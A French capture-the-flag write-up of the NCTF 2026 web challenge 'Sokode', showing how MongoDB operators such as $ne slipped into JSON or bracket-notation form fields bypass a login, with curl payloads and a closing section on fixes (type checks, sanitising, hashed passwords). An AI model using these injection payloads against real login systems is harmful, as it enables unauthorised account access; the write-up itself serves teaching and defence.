---
title: "NCTF 2026 : Sokode (injection NoSQL)"
description: "Se connecter sans mot de passe en glissant des opérateurs MongoDB dans le formulaire."
date: 2026-11-30 09:50:00 +0000
categories: [Writeups, NCTF 2026]
hidden: true
tags: [ctf, nctf, web]
---

## Résumé du challenge

| Attribut | Détails |
|:---|:---|
| **Événement** | NCTF 2026 (CTF national du Togo) |
| **Catégorie** | Web (injection NoSQL) |
| **Flag** | `NCTF{...}` (propre à l'instance) |
| **Résolu par** | **5KY11D01** |

---

![Sokode : aperçu](/assets/img/posts/nctf/nctf-sokode-01-brief.svg){: .shadow .rounded-10 }


### Write-up de Sokode

Un formulaire de connexion adossé à **MongoDB**. Contrairement au SQL, Mongo interroge avec des **objets** (`{"username": "...", "password": "..."}`). Si l'application construit la requête directement à partir du JSON ou des paramètres envoyés, on peut y glisser des **opérateurs** Mongo comme `$ne` (*not equal*) ou `$gt` (*greater than*).

#### L'idée

Une requête d'auth typique :

```js
db.users.findOne({ username: req.body.username, password: req.body.password })
```

Si j'envoie `password = {"$ne": null}`, la condition devient « mot de passe **différent de null** », c'est-à-dire **vrai pour tout le monde**. On se connecte sans connaître le mot de passe.

#### Exploitation

Deux formes selon la façon dont le serveur parse l'entrée.

- **JSON** (si l'endpoint accepte `application/json`) :

  ```bash
  curl -s https://<instance>/login \
    -H 'Content-Type: application/json' \
    -d '{"username":{"$ne":null},"password":{"$ne":null}}'
  ```

  Pour cibler l'admin : `{"username":"admin","password":{"$ne":null}}`.

- **Form-urlencoded avec notation « bracket »** (Express plus `qs` la transforme en objet) :

  ```bash
  curl -s https://<instance>/login \
    --data-urlencode 'username=admin' \
    --data-urlencode 'password[$ne]=x'
  ```

On récupère ensuite le cookie de session ou la page d'admin contenant le flag.

#### La logique derrière le challenge

Le challenge casse l'idée reçue « *NoSQL = pas d'injection* ». La vulnérabilité ne vient pas du langage mais de la **confiance au typage de l'entrée** : le code attend une *chaîne* mais reçoit un *objet*, et Mongo interprète cet objet comme une **sous-requête**. C'est l'équivalent conceptuel de l'injection SQL, transposé au monde document. Le joueur apprend à penser « quel type l'application attend-elle, et que se passe-t-il si j'envoie autre chose ? ».

#### Comment corriger

**Forcer le type** des entrées : rejeter tout ce qui n'est pas une chaîne pour `username` et `password` (`if (typeof username !== 'string') return 400`). Côté Express, assainir avec `express-mongo-sanitize` (il supprime les clés commençant par `$` ou contenant `.`). Et bien sûr, **ne jamais stocker les mots de passe en clair** : utiliser `bcrypt` ou `argon2` et comparer le hash, ainsi `{"$ne":null}` ne peut pas « matcher » un mot de passe.


![Sokode : exécution](/assets/img/posts/nctf/nctf-sokode-02-run.svg){: .shadow .rounded-10 }

---

*Challenge résolu par **5KY11D01***
